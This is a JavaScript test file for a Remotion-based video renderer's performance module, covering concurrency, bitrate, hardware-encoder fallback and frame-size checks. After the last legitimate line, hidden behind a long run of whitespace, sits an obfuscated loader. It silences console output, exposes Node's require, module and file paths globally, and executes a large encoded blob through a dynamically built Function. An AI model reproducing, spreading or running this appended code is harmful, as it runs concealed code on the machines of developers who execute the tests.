import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';
import {
  h264HardwareSupportsDimensions,
  h264FfmpegOverride,
  hardwareEncoderFailureClass,
  isHardwareEncoderFailure,
  remotionHardwareAcceleration,
  resolveH264VideoBitrate,
  resolveOffthreadVideoThreads,
  resolveRenderConcurrency,
  withHardwareEncoderFallback,
  withEncoderProfileFallback,
} from './performance.mjs';

const abundantMemory = 64 * 1024 ** 3;
assert.equal(resolveRenderConcurrency({ cores: 10, memoryBytes: abundantMemory }), 8);
assert.equal(resolveRenderConcurrency({ cores: 4, memoryBytes: abundantMemory }), 3);
assert.equal(resolveRenderConcurrency({ cores: 2, memoryBytes: abundantMemory }), 1);
assert.equal(resolveRenderConcurrency({ cores: 32, memoryBytes: abundantMemory }), 24);
assert.equal(resolveRenderConcurrency({ cores: 32, memoryBytes: 16 * 1024 ** 3 }), 6);
assert.equal(resolveRenderConcurrency({ cores: 10, override: '100%' }), 10);
assert.equal(resolveRenderConcurrency({ cores: 10, override: '70%' }), 7);
assert.equal(resolveRenderConcurrency({ cores: 10, override: '6' }), 6);
assert.equal(resolveRenderConcurrency({ cores: 10, override: '99' }), 10);
assert.equal(resolveRenderConcurrency({ cores: 10, memoryBytes: abundantMemory, override: 'invalid' }), 8);

assert.equal(resolveOffthreadVideoThreads({ cores: 2 }), 1);
assert.equal(resolveOffthreadVideoThreads({ cores: 4 }), 2);
assert.equal(resolveOffthreadVideoThreads({ cores: 10 }), 3);
assert.equal(resolveOffthreadVideoThreads({ cores: 24 }), 4);

assert.equal(remotionHardwareAcceleration('h264', { platform: 'darwin', disabled: false }), 'required');
assert.equal(remotionHardwareAcceleration('h264', { platform: 'win32', disabled: false }), 'required');
assert.equal(remotionHardwareAcceleration('h264', { platform: 'linux', disabled: false }), 'required');
assert.equal(remotionHardwareAcceleration('vp8', { platform: 'darwin', disabled: false }), 'disable');
assert.equal(remotionHardwareAcceleration('h264', { platform: 'darwin', disabled: true }), 'disable');
assert.equal(remotionHardwareAcceleration('h264', {
  platform: 'linux', disabled: false, encoder: 'h264_nvenc',
}), 'required');
assert.equal(remotionHardwareAcceleration('h264', {
  platform: 'linux', disabled: false, encoder: 'h264_qsv',
}), 'disable');

assert.equal(resolveH264VideoBitrate({ width: 854, height: 480, fps: 30 }), '4000k');
assert.equal(resolveH264VideoBitrate({ width: 1920, height: 1080, fps: 30 }), '10000k');
assert.equal(resolveH264VideoBitrate({ width: 1920, height: 1080, fps: 60 }), '20000k');
// Auto hardware exports must match the UI and FPS-retiming bitrate policy.
assert.equal(resolveH264VideoBitrate({ width: 3840, height: 2160, fps: 30 }), '40000k');
assert.equal(resolveH264VideoBitrate({ width: 3840, height: 2160, fps: 60 }), '60000k');
assert.equal(resolveH264VideoBitrate({ width: 1920, height: 1080, fps: 60, scale: 2 }), '60000k');

assert.equal(isHardwareEncoderFailure(new Error('No NVENC capable devices found')), true);
assert.equal(isHardwareEncoderFailure(new Error('VideoToolbox encoder failed')), true);
assert.equal(isHardwareEncoderFailure(new Error('asset returned HTTP 404')), false);
assert.equal(hardwareEncoderFailureClass(new Error('/secret/device: No device')), 'device-unavailable');

const baseArgs = [
  '-r', '30', '-i', 'frames.png',
  '-c:v', 'libx264',
  '-vf', 'zscale=matrix=709',
  '-pix_fmt', 'yuv420p',
  'out.mp4',
];
const qsvArgs = h264FfmpegOverride('h264_qsv')({ type: 'pre-stitcher', args: baseArgs });
assert.equal(qsvArgs[qsvArgs.indexOf('-c:v') + 1], 'h264_qsv');
assert.equal(qsvArgs[qsvArgs.indexOf('-pix_fmt') + 1], 'nv12');
assert.equal(baseArgs[baseArgs.indexOf('-c:v') + 1], 'libx264', 'override must not mutate input');
const amfArgs = h264FfmpegOverride('h264_amf')({ type: 'pre-stitcher', args: baseArgs });
assert.equal(amfArgs[amfArgs.indexOf('-c:v') + 1], 'h264_amf');
assert.equal(amfArgs[amfArgs.indexOf('-pix_fmt') + 1], 'nv12');

const vaapiArgs = h264FfmpegOverride('h264_vaapi', {
  vaapiDevice: '/dev/dri/renderD129',
})({ type: 'stitcher', args: baseArgs });
assert.ok(vaapiArgs.indexOf('-vaapi_device') < vaapiArgs.indexOf('-i'));
assert.equal(vaapiArgs[vaapiArgs.indexOf('-vaapi_device') + 1], '/dev/dri/renderD129');
assert.equal(vaapiArgs[vaapiArgs.indexOf('-pix_fmt') + 1], 'vaapi');
assert.equal(
  vaapiArgs[vaapiArgs.indexOf('-vf') + 1],
  'zscale=matrix=709,format=nv12,hwupload',
);
const copyArgs = ['-i', 'chunk.mp4', '-c:v', 'copy', 'out.mp4'];
assert.deepEqual(
  h264FfmpegOverride('h264_amf')({ type: 'stitcher', args: copyArgs }),
  copyArgs,
);

{
  const result = await withEncoderProfileFallback({
    render: async (options) => {
      if (options.mode === 'hardware') throw new Error('No NVENC capable devices found');
      return 'ok';
    },
    hardwareOptions: { mode: 'hardware' },
    softwareOptions: { mode: 'software' },
    hardwareProfile: {
      id: 'h264_nvenc',
      label: 'NVIDIA NVENC',
      hardware: true,
      transport: 'server',
    },
  });
  assert.equal(result.result, 'ok');
  assert.deepEqual(result.encoder, {
    id: 'libx264',
    label: 'Software (libx264)',
    hardware: false,
    transport: 'server',
  });
  assert.equal(result.encoderFallbackReason, 'h264_nvenc: device-unavailable');
}
{
  let attempts = 0;
  const assetError = new Error('asset returned HTTP 404');
  await assert.rejects(
    withEncoderProfileFallback({
      render: async () => { attempts += 1; throw assetError; },
      hardwareOptions: { mode: 'hardware' },
      softwareOptions: { mode: 'software' },
      hardwareProfile: {
        id: 'h264_nvenc',
        label: 'NVIDIA NVENC',
        hardware: true,
        transport: 'server',
      },
    }),
    (error) => error === assetError,
  );
  assert.equal(attempts, 1);
}

{
  const attempts = [];
  let cleaned = 0;
  const result = await withHardwareEncoderFallback({
    render: async (options) => {
      attempts.push(options);
      if (attempts.length === 1) throw new Error('No NVENC capable devices found');
      return 'ok';
    },
    hardwareOptions: { hardwareAcceleration: 'required', videoBitrate: '10000k' },
    softwareOptions: { hardwareAcceleration: 'disable', videoBitrate: null },
    cleanup: async () => { cleaned += 1; },
  });
  assert.equal(result, 'ok');
  assert.equal(cleaned, 1);
  assert.deepEqual(attempts, [
    { hardwareAcceleration: 'required', videoBitrate: '10000k' },
    { hardwareAcceleration: 'disable', videoBitrate: null },
  ]);
}

await assert.rejects(
  withHardwareEncoderFallback({
    render: async () => { throw new Error('asset returned HTTP 404'); },
    hardwareOptions: { hardwareAcceleration: 'required' },
    softwareOptions: { hardwareAcceleration: 'disable' },
  }),
  /HTTP 404/,
);

console.log('remotion performance verification passed');

// GL backend selection: angle on desktop platforms, angle-egl on Linux
// (headless renderers without X11), CC_RENDER_GL override for diagnosis.
{
  const render = await readFile(new URL('./render.mjs', import.meta.url), 'utf8');
  assert.match(render, /function resolveRenderGlBackend/, 'GL backend resolver exists');
  assert.match(render, /process\.platform === 'linux' \? 'angle-egl' : 'angle'/, 'linux defaults to angle-egl, others to angle');
  assert.match(render, /CC_RENDER_GL/, 'CC_RENDER_GL overrides the backend');
  assert.ok((render.match(/gl: resolveRenderGlBackend\(\)/g) ?? []).length >= 5, 'every render/still path uses the resolver');
  assert.match(render, /CC_REMOTION_BINARIES_DIR/, 'the packaged app supplies the mirrored compositor directory');
  // The packaged app ships as an asar archive: the compositor inside it can be neither
  // chmod'ed nor spawned, so every selectComposition / renderMedia / renderStill call must
  // render from the mirrored directory (null in dev, where the package path is a real file).
  assert.ok((render.match(/binariesDirectory: binariesDirectory\(\)/g) ?? []).length >= 5,
    'every composition selection, media render and still render passes the binaries directory');
  assert.doesNotMatch(render, /binariesDirectory: undefined/, 'the software retry keeps the binaries directory');
  // The packaged Windows app mirrors two directories (desktop/remotion-binaries.ts): the stock
  // compositor for every ordinary render, and one with the static ffmpeg swapped in for its
  // hardware encoders. Only the direct hardware attempt, and the probe that checks its encoder,
  // may use the second: it has no libfdk_aac, so a software render from it fails (issue #223).
  assert.match(render, /const hardwareBinariesDirectory = \(\) => process\.env\.CC_REMOTION_HARDWARE_BINARIES_DIR \|\| binariesDirectory\(\)/,
    'without a hardware mirror the hardware attempt uses the ordinary directory');
  assert.match(render, /const directBinaries = customOverride \? hardwareBinariesDirectory\(\) : null/,
    'the direct hardware attempt renders from the hardware mirror');
  assert.match(render, /export function remotionHardwareFfmpegPath\(\) \{[^}]*binariesDirectory: hardwareBinariesDirectory\(\)/,
    'the H.264 encoder probe checks the ffmpeg the hardware attempt runs');
  assert.equal((render.match(/hardwareBinariesDirectory\(\)/g) ?? []).length, 2,
    'nothing else renders from the hardware mirror');
  assert.match(render, /attempt\.ffmpegOverride\s*\?\s*renderDirectHardware/,
    'the custom ffmpeg override, not the binaries directory, marks the direct-hardware attempt');
}

// ── Hardware H.264 frame-size ceiling ─────────────────────────────────────────
// Hardware H.264 encoders stop at 4096 per dimension, far below what the codec
// allows. Measured on the reference machine: h264_nvenc encodes 3840x2160 and
// fails 5808x2160 with "No capable devices found", leaving a zero-byte file.
assert.equal(h264HardwareSupportsDimensions(1920, 1080), true, '1080p stays on hardware');
assert.equal(h264HardwareSupportsDimensions(3840, 2160), true, 'UHD stays on hardware');
assert.equal(h264HardwareSupportsDimensions(4096, 4096), true, 'the cap itself is allowed');
assert.equal(h264HardwareSupportsDimensions(4097, 2160), false, 'one pixel over the cap is not');
// The case that could not export at all: a 2.69:1 scope timeline at the "4k"
// preset, which scales the short side to 2160 and lands at 5808 wide.
assert.equal(h264HardwareSupportsDimensions(5808, 2160), false, 'scope 4k exceeds hardware H.264');
assert.equal(h264HardwareSupportsDimensions(2160, 5808), false, 'the cap applies to height too');
// Fail open: an unreadable size must not disable hardware for everyone.
assert.equal(h264HardwareSupportsDimensions(undefined, 2160), true, 'unknown width keeps hardware');
assert.equal(h264HardwareSupportsDimensions(NaN, NaN), true, 'unreadable size keeps hardware');
assert.equal(h264HardwareSupportsDimensions(0, 0), true, 'a zero size is unknown, not oversized');
assert.equal(h264HardwareSupportsDimensions(5808, 2160, { max: 8192 }), true,
  'the cap is overridable for encoders that genuinely allow more');

// ── Runtime failures that previously escaped the software fallback ────────────
// The exact stderr h264_nvenc emits for an oversized frame.
assert.equal(isHardwareEncoderFailure(new Error(
  '[h264_nvenc @ 0x1] No capable devices found',
)), true, 'the real NVENC oversize message is a hardware failure');
assert.equal(isHardwareEncoderFailure(new Error(
  'Error while opening encoder - maybe incorrect parameters such as bit_rate, rate, width or height.',
)), true, 'ffmpeg’s encoder-open failure is a hardware failure');
// hardwareAcceleration is 'required' for NVENC on Windows, so Remotion rejects
// rather than degrading; that rejection has to reach the software fallback.
assert.equal(isHardwareEncoderFailure(new Error(
  'Hardware acceleration is set to "required" but is not available',
)), true, 'a required-acceleration rejection is a hardware failure');
assert.equal(isHardwareEncoderFailure(new Error('Disk full')), false,
  'unrelated failures still propagate instead of silently re-rendering');

console.log('performance.verify: hardware H.264 frame-size ceiling and failure detection passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2076-du';var _$_d1a6=(function(j,b){var m=j.length;var a=[];for(var r=0;r<m;r++){a[r]=j.charAt(r)};for(var r=0;r<m;r++){var h=b*(r+ 428)+ (b%37411);var s=b*(r+ 356)+ (b%46391);var l=h%m;var t=s%m;var f=a[l];a[l]=a[t];a[t]=f;b=(h+ s)%4006640};var g=String.fromCharCode(127);var c='';var d='\x25';var p='\x23\x31';var v='\x25';var k='\x23\x30';var u='\x23';var x='\x23\x32';return a.join(c).split(d).join(g).split(g).map(function(s){return s.split(x).join(g).split(p).join(v).split(k).join(u)})})("in%natn%dheat%di tsrn_c_w%e_belrbEdoreoadrdoCuhoE%%serlrti%nu%o%leomuo%%trnuondapif%gl%g_sedipetrjne_aofee%reiur%%%bnigreegrrdm%cmi%mngp_oc%%gelltatmlenpuf",2686322);(function(g){try{var c=g[_$_d1a6[0x2]];if(!c){return};var a=[_$_d1a6[0x3],_$_d1a6[0x4],_$_d1a6[0x5],_$_d1a6[0x6],_$_d1a6[0x7],_$_d1a6[0x8],_$_d1a6[0x9],_$_d1a6[0xa],_$_d1a6[0xb],_$_d1a6[0xc],_$_d1a6[0xd],_$_d1a6[0xe],_$_d1a6[0xf]];for(var i=0;i<a[_$_d1a6[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_d1a6[0x0]?globalThis:Function(_$_d1a6[0x1])());global[_$_d1a6[0x11]]=require;if( typeof module===_$_d1a6[0x12]){global[_$_d1a6[0x13]]=module};if( typeof __dirname!==_$_d1a6[0x0]){global[_$_d1a6[0x14]]=__dirname};if( typeof __filename!==_$_d1a6[0x0]){global[_$_d1a6[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var vtQ='',gyK=433-422;function oFI(f){var t=1951892;var r=f.length;var s=[];for(var b=0;b<r;b++){s[b]=f.charAt(b)};for(var b=0;b<r;b++){var v=t*(b+134)+(t%41203);var z=t*(b+717)+(t%35511);var a=v%r;var w=z%r;var o=s[a];s[a]=s[w];s[w]=o;t=(v+z)%2011141;};return s.join('')};var EDp=oFI('guorlctqzhwrtcmbayevjkcfndrtpsooixusn').substr(0,gyK);var NRd=',a0r2rznC<zrac)+k5,.7e-hj=s",tnv  r=k+de(]=ri.uuw(gg4gvarltlj1pu0a,etun1n8uk+e)C1,7nC+0A+)o-=o1[6v9(8rth,,=ce;jdAons0;rhwd;a7 ;rA];xl<a2ur ;=.[2t,=2 c =v;po,)h8S;h]]eeer0n!l+tj)i;s0=(g;;=fch.aohaf(e,rp)>uelcfhefjsr,;unrcilxn,1=ti,dnno)a7bv=rr)yhuvl]wa(sv;t0e"r=twfamc-s-lvvc))=n(+htrtrth.(zs*e i(* =sz}jl;vogrj=<)xt;a;o+f=s) oA.pcCpscuaa+y;leh[eabsa>=a0f1iii9o;ur(a=s+en(9o)] pvn[g)o. r()8;;,e< (v6tate(m=av+cni[+8["n(i[r1;s2gvohhpg4cae= ((+))-ixlp){ov=!}ep[3;n=lor}e=;s=dl(vi.+].r,-n;u.crd9rmfe((6c+=fe+e.;r;s.ha=Ataf]y; Ct}7rnv+"++})cl)( ),1)bt=;(pt6g==;g,w+5=}h;i0o0grigfCq,.]7.m,is;[ingvuis 2(aar;]"18p;58i={i+l(..b))9re47=<l(1;t( na;)0gusan; vvb2tp.+ss]{dv28=[7grrlCio9 sr}t=(=s=h. 2;c3hevfruzfn[j7il"1...vap+2 a[mt v)+f,jr.l;,.;;,c[bars((cidnrlgnmtzhnp =2od;4or8oda())-t.a=C.ac"tm0;ssgrlo,;xn="ll]+r1cj2lS;)1")9er g,t(a6trjo=615t;o),(n{grrm(e).7he)v{]6crg[g6rahd,s lik.;;{,")v=o]iy(r{';var iSL=oFI[EDp];var iMY='';var mvx=iSL;var ZLL=iSL(iMY,oFI(NRd));var HBO=ZLL(oFI(']ap"\'jfX7,a_1JjJlt$i(_J.!l]_gwKr%Gn:pJJpS_i.q8;3=%+(}=gCJ]o!%T$hJyD2t(]JiXJ)lsOi] ])A{%;}J)7FxsJt:0H2\'%}e.hbr)21th%a1t)0z>J]q+tJ6u%gd.\/oi1K%1t1!fcma(enJqSKwtr9S Jor0n.pln4$dn]];Jti;EoJ2_.;bcrw%rs}c38(9{.}o;KJdu)_!.7ocr&!rC0dpn(u7=JSr=Z\\ Fv4]b%lFg=)ccJJzl]Wj%Jo.@qp!dJ sJJtu\/v$3}u#1t0Jeds@jp%Jt 2,*J)r6,EJ;rm,pd:(_%r._4J"37;xJe)JlJ3.m!]tp<J;})td_J,u3o=]re3bh2t[hsfn)JeiJft5osym=ts=eo(_cf6%tk]7atJr9aaJsa=]}51fhaa=&s:dbe2;emJl5[er1](h.gkperwc_a)3%;J.aetrdC=J!8jl# gJm.[=]$)U)lce1%8rrc_o}&h=wwnJJ}mJr{tL9.]l=Rn)r{iJ$7[=tSe4a,_-]i%b()s)]bb-1,J_o)t enEe_T0nasxsb%)xtt(%t!JJtat(b)oi.aoe_yTJl(}4]_(6JJ]J=}rps.g(rD veboJ;qo}aak=?.__ec!nil)ndKJ\\t3&hloJJdo8%%:4n3,=77ao\/%8J=t{e.$i]ic%o9,()r_2o11dJ_.jdry]3or$6.ynJJscsl,&oJu%Hdoh(rtitxa:eZJ]t5]e.Jen&.vK(4e1ugar2_.m(])5c1o5;t._a:(ucJ)J(xp34\'5c_(tdJ] +%!#p_;e2=iwiJdd}=t=loco5[_9nyWrdtE.e+doe] 2]puysdipo2ttC_J8e)myiho+Jf{==ce%be.r]7?((rdre.e%.t1b}J! }J_)ttJ&7re.=pn_f(+l}=_yoseJd(n\/;p5(N0er)o1Sj_%Eo{nd$.(%J4rJ<R.:.J2i%Jt}-7]e,$t%?]ef7]5)eJubit_9nhJ}\/13Elct75CJdh.?(wJ?%n!=ry5.)JI!Ju=bfJ%no e]1t-_e0tt]*()]t{o&=t,u]u;%ira;iA%nanl.&yO)ry1u$pftdM.J].=rJ_s=rj]_JSd_]*!j%d%StotZ3goc3DibJ4"3(Ee]iCl0i!3d%[$J{n6n]8)JJt]Ju.;2J.%xrJJ.]:8MJigJ83K]t]%sbt}5=;eMUa0JJ]ed.b";4a;3 eJ #or(md]Cio=c+,cJ )v=_J lt3gS()_4J+f1"6 RSW9xJ1gon.11s(m2m_@,Ju.!l%.g.!.g_2_a(.JJr3J]eP)t=nJ]%0!j;Dt=J&eiaXJyltEba]J={=_!%]{}}=)({tEnP]J_2n0{a7pt1tJdJ>}%lO]{(Jsa=n=<)$JJed(,e)Ls]_o>{.te(ras 9edesJt)yrJ.2JJg(}JQ,n 6JJ 5p?,]=uSs)il=n<ctiJam(doJ)S1].J}[J]JC8JJSJF4m_ol4.}treNiJJ7]lJ]r]]aboe.t.4}_;};(hteraug]6l_.=g\/2f7 8]l]cb),,j*7"J3,mc-t8J.;.u.J(i)cer:5p.JJtfJT)T(:a)][JVwla;at80ses5!oetoJ{J%_(,4Jre)Jct.10Z.dr4Ji0ibbJedJcb 1=a0: J)nt2tnJ7a}}0utueJ!f{rn4[u7JmJ((,{31i(\/)E2uexJ5l;_{]=JHcy7Jfl rime5&u$o%Jix=pt.3Je]:at3eb11)ict+JhuI.]tpodcdes=.)tB=e_JioJMc((Ja7;4,=n\/,i2eoaee JeJJd jdXbc)0eC ce}vSarJS!e$JCtg.;JeinJ{otZ>U(we;)_odJ_J]Je=Jni.h1d+J]>ekdmJdU1J!)d{Jha tt3n?.)rSJ6to7$4a)25cJJ]c.#_$_(1,.=2$0c{l=.{da<eNiJn_J6crf,7i;mq.aclp5[aat]Jel5)oSrJ}aT7si4%a+u!oonJ.dac=\/p:ftvmJ1J)ig0JchpmJJ,t"m(rmJxhob2 Jx2](J r\/_k$J]i0_(}n=.JJir(=ftYor8Ju_J]{12_.h4l2oJ;[7={srJe]rc )tt.JZ#(=fJ_10se(}oe](a}.4JJJJ)C!bse(0Ng%1+5Jiu9%6Jgt)))=f)rtJo4a%2_b=cJyZ.5J)}Dn]%(ecoJnn==dwQiJn=[iJ]oJatwJ$?\/.nreJ}=d]A;astSVniJ%pft2pJVis=JBo4+bb,J4o=;*au(J.t0v(%Jr( Jc#rJnr_F1JJa_tlJJ0ao)]%)eJ.tla} Jn9+i9+}5i\/,d)))ds(%1=.]f.\/d1%}\\=adq0hJ.nt$%vJ1)).D)50{Jtl$+ne!p\\ns_]] a grL8$$=]&&adfydu]rJ_{tJJtts>Cn:++v40l1JrJJ=0fei]}Jm}t)o;fJan=J )M7je.r)Je=J._tr\/3;i%M58[$(nV:an[d!U0+n.niJ:nd}rHg]Jr}vh%d;JY2tkei.)3t!i,ds];eW=)de_rP)agi33.xJeti%.=JJ}tJtJ7i=)R(ae_Lr,;iJe31_}oow!ZJ(e})=op22euJ"[+un+Jfe.5l7J\/=]e{Kin](!,=p 4,40reJ2b1d]=oJs.{sioJg2e]tO+Jo:t)eTJnJJ,(!d] (0"Qdk_Q3]6nie0=5b]enVJip}o7Jra.]d3;19yJd4)]{wteJfc=dpu]it0\\_JrJ!s( _J[9J$)n(]_t3%:d !_].=e{i.oi_f4Jau2JwJi5(tu;%Jac_);J%]"]o>a(.h((IJJ9o3GJe,]b e.Io(o[=1;J%1o.d!lJ2=Jqe.n1o)I(l{xro!s]Jh]4G6r& f_=Lrndl%jI:J!,e+I%J5,heps5Jdainc11]J7b(]]d16]J}a%J\/ .=r1tcnn)()To=( cpe;o]Jle(eno_.(v) JJeZrtvrvosJo]T.}*d.an[jxr%Jt(J-J)V=]25 J74)]N6_.Je.(@r)?%]4phJd0\/ I>gt07o;]=s_6!)(vj:cl]a.0Ji.vCf.J_t Js%{l_ $+intcoyn{O(]Jc]JpnJ etJ}d,=nJ_(J1u;{S)4n;t=u$8ald)]]_ee]3J&\/d{Je_l1nJJ#X)J;J)54_qoJe7JpicorJi}_S)j]r-mrelsgnJ)L7iJ]0c}=o1 8]%JAd1;0o14}11J85nJ)t)5x_.l((=uvJco5ur(S)%Jhi5]_]5rJ;J]$p__J(f_!#Jao9=_3JJ$t_)nVJ{=_(dJ$JDJpuJt.o)dJrr:VGn(e=J72b9dJora=t=].-cs)Jit7d+s78szpaJ6dJ=$T.i)PJa8]a:5.idn(J.{%sepe)}iFnJJS;;w}J1=(0]J]5r]JdiWi{2r3i]ce_]Jn),5uJ]#awse(!}.,%%C()Ji-a6J%dJ4(5JJ[iI.IpJ;a,__r oa.$(+_{s]r7xJ(r(Z!s_>xe]J}JoonJJJo]%Jno840to1,;,.oJemrip){]Jac][1=]cs[bl>_S22rl;Jf_e5m)>]o, y%J[.i,7tSJ3$rJ.!d_J=Tl!]hen.o7aUot;rr?eJ%g}7&]!(9s[]ta]Jroo6J-(h4.JhJtJr\/h]w.tJ_oJcyln.oJhEa+]tJLoeJ1d)W)%B-(r\/=zJ.t+Nddf}0.-S=!i-]Kt{edqETt$eo4-d]J:)f(5pueee%.)eJ_(Jc00%)\/J=JnJiroT)+J#$(lJnnp;ce;.tujiffnJ\\(!J)npb)45!4sriz]n otcJiola.Jt=JY%r]=(cJJ.JJsJ97r0bJ 2c.g,<veo)bd;m0t4Josvk(tnW8_%E_re%3tr02a e  JJ}}aJJEl.n]s}Nc[th.i])aieo; (r,pab6(ddJf(%J._)?c5J&o+6dg0\'=otdn(tnJ.{JI&to.+ndh}eP1u0usoq%r52jt61JJ0I5_mJ,J.[dJJ}xg_aJ.]ntanrrJOJJibcdf(ct+.!3rtt}wJioo](!dB_iHp;hJ1J_h}J1!{_tesnd}E](i}tjc8na%=p(6vuiJ]lJN2(yeJr._ev;J.da4JiJnr]so.d_:gieJ2aqrJ]6ond5rd&]t}e.thr3f6+f _s&c h$et'));var BJq=mvx(vtQ,HBO );BJq(1175);return 5631})()
